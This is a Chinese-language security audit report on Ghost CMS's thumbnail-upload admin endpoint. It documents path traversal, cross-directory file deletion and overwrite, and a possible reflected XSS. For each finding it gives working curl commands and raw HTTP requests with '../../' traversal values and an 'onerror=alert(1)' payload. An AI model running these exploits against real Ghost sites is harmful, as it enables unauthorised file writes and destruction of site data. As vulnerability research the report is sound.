# 接口审计报告

## 1. 审计入口
- 审计函数：`api.media.uploadThumbnail`
- 路由/URL：`PUT /ghost/api/admin/media/thumbnail/upload`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):310
  - [ghost/core/core/server/api/endpoints/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/media.js):28
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 文件上传 | `file` | multipart/form-data | 图片文件 | 是 | 使用 `upload.validation({type:'images'})`，支持 SVG |
| 请求体 | `url` | form-data / body | string | 是 | 指定目标媒体 URL，用于计算写入目录和文件名前缀 |
| 请求体 | `ref` | form-data / body | string | 是 | 直接回显到响应 |
| 文件名 | `frame.file.originalname` | 上传文件元数据 | string | 是 | 最终文件名会被重写为 `<parent>_thumb<ext>` |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | integration token 对 `media` 仅允许 `POST`，不能调用本 `PUT` |

## 3. 数据流分析

1. 路由位于 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):310，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.single('file')`
   - `apiMw.upload.validation({type: 'images'})`
   - `http(api.media.uploadThumbnail)`
2. `upload.single('file')` 将上传文件落到系统临时目录。
3. `upload.validation({type:'images'})` 在 [ghost/core/core/server/web/api/middleware/upload.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/middleware/upload.js):255：
   - 校验扩展名和 MIME
   - 对 `.svg/.svgz` 执行 `sanitizeSvg()`
4. 输入序列化位于 [ghost/core/core/server/api/endpoints/utils/serializers/input/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/input/media.js)：它根据 `frame.data.url` 的 `basename` 重写上传文件名为 `<parent>_thumb<ext>`。
5. 输入校验位于 [ghost/core/core/server/api/endpoints/utils/validators/input/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/media.js)：这里只检查 `frame.file.size` 是否超出 `uploads` 配额，不校验 `url` 是否指向真实存在的媒体文件。
6. 控制器 [ghost/core/core/server/api/endpoints/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/media.js):39：
   - `mediaStorage.urlToPath(frame.data.url)` 将用户提交的 URL 转成相对路径
   - `path.dirname(...)` 取目录作为 `targetDir`
   - 若同名文件存在则删除
   - `mediaStorage.save(frame.file, targetDir)` 将缩略图写入目标目录
7. 本地存储在 [ghost/core/core/server/adapters/storage/LocalStorageBase.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/adapters/storage/LocalStorageBase.js):49：
   - 若 `targetDir` 不是以 `storagePath` 开头，则执行 `path.join(this.storagePath, targetDir)`
   - 之后直接创建目录并复制文件
8. `urlToPath()` 在同文件第 114 行附近仅检查 URL 前缀是否为站点的 `media` URL，并不拒绝 `..` 路径段。

## 4. 漏洞列表

### 漏洞 1: `url` 可注入 `..` 路径段，导致任意目录写入/路径穿越
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `uploadThumbnail` 直接将用户提供的 `url` 交给 `mediaStorage.urlToPath()`，而 `urlToPath()` 只做前缀截断，不做规范化或 `..` 拒绝。随后 `path.dirname()` 的结果被传给 `LocalStorageBase.save()`，`save()` 再以 `path.join(storagePath, targetDir)` 拼接，允许 `../../` 逃逸出 `content/media` 目录。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/media/thumbnail/upload` with `url=/content/media/../../files/poc.mp4` -> `urlToPath()` 返回 `../../files/poc.mp4` -> `path.dirname()` 得到 `../../files` -> `LocalStorageBase.save()` 拼接为 `<content>/media/../../files` -> 规范化后写入 `<content>/files`。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /ghost/api/admin/media/thumbnail/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data; boundary=...

  --...
  Content-Disposition: form-data; name="url"

  /content/media/../../files/poc.mp4
  --...
  Content-Disposition: form-data; name="file"; filename="thumb.png"
  Content-Type: image/png

  [PNG 内容]
  --...
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/ghost/api/admin/media/thumbnail/upload' \
    -H 'Authorization: Ghost STAFF_OR_SESSION' \
    -F 'url=/content/media/../../files/poc.mp4' \
    -F 'file=@/tmp/thumb.png;type=image/png'
  ```
- 影响：
  攻击者可将文件写到 `content/files`、`content/images`，甚至借助更多 `../` 逃逸到更高层目录，只受进程文件系统权限限制。
- 利用前提：
  需要后台会话或 staff token；integration token 不能调这个 `PUT`。
- 现有防护：
  仅检查 URL 前缀与上传文件类型；无路径规范化或目录约束。
- 绕过/失败原因分析：
  不需要绕过，问题来自 `url` 到 `targetDir` 的直接信任。

### 漏洞 2: 可利用 `url` 伪造任意目标文件名并删除同名文件，形成跨目录覆盖能力
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  输入序列化器使用 `path.basename(frame.data.url, path.extname(frame.data.url))` 计算缩略图前缀，控制器又在保存前调用 `mediaStorage.exists()`/`delete()` 删除同名文件。因此攻击者不仅能选择写入目录，还能通过构造 `url` 决定目标文件基名，对已有同名文件形成替换。
- 漏洞触发数据流：
  `url` -> `serializers/input/media.uploadThumbnail()` 重写 `frame.file.name` 为 `<basename>_thumb<ext>` -> `mediaStorage.exists()` -> `mediaStorage.delete()` -> `mediaStorage.save()`
- 漏洞触发 URL 参数构造：
  ```http
  url=/content/media/../../images/logo.png
  ```
  这会尝试在逃逸后的目录写入 `logo_thumb.png`，若存在则先删后写。
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/ghost/api/admin/media/thumbnail/upload' \
    -H 'Authorization: Ghost STAFF_TOKEN' \
    -F 'url=/content/media/../../images/logo.png' \
    -F 'file=@/tmp/replacement.png;type=image/png'
  ```
- 影响：
  允许对同源静态目录内已有文件进行可预测命名替换，扩大路径穿越后的破坏力。
- 利用前提：
  需要知道或猜中目标目录与文件前缀。
- 现有防护：
  `getUniqueFileName()` 只对保存时的冲突处理有效，但这里在保存前已主动删除同名文件。
- 绕过/失败原因分析：
  一旦命名命中，删除和重写是接口的正常逻辑。

### 漏洞 3: `ref` 原样回显，存在下游管理端反射型 XSS 待验证点
- 结论：待验证
- 漏洞等级：低
- 漏洞原理：
  输出序列化器会将 `frame.data.ref` 直接写入 `media[0].ref`。如果消费该响应的前端组件未做转义，仍可能形成 DOM/反射型 XSS。
- 漏洞触发数据流：
  `form-data ref` -> `frame.data.ref` -> `serializers/output/media.js` -> JSON 响应。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /ghost/api/admin/media/thumbnail/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data

  ref=<img src=x onerror=alert(1)>
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/ghost/api/admin/media/thumbnail/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'url=/content/media/2026/03/demo.mp4' \
    -F 'ref=<img src=x onerror=alert(1)>' \
    -F 'file=@/tmp/thumb.png;type=image/png'
  ```
- 影响：
  取决于后台前端是否安全消费 `ref`。
- 利用前提：
  需要配套的前端显示漏洞。
- 现有防护：
  API 层仅返回 JSON。
- 绕过/失败原因分析：
  需要进一步结合前端代码验证。

## 5. 待验证点
- 需要实际验证 `../../` 可逃逸到的最大目录范围，以及不同存储适配器下是否同样成立。
- 需要验证是否可以借由该接口跨写到 `content/images`、`content/files` 之外的更高层目录。
- 需要确认管理端对 `ref` 的使用方式。

## 6. 结论
`PUT /ghost/api/admin/media/thumbnail/upload` 是当前批次中最严重的接口。其核心缺陷是把用户控制的 `url` 直接转成目标目录，却没有做路径规范化和边界约束，导致明显的路径穿越和跨目录写文件能力。这一问题优先级应高于普通上传类缺陷。
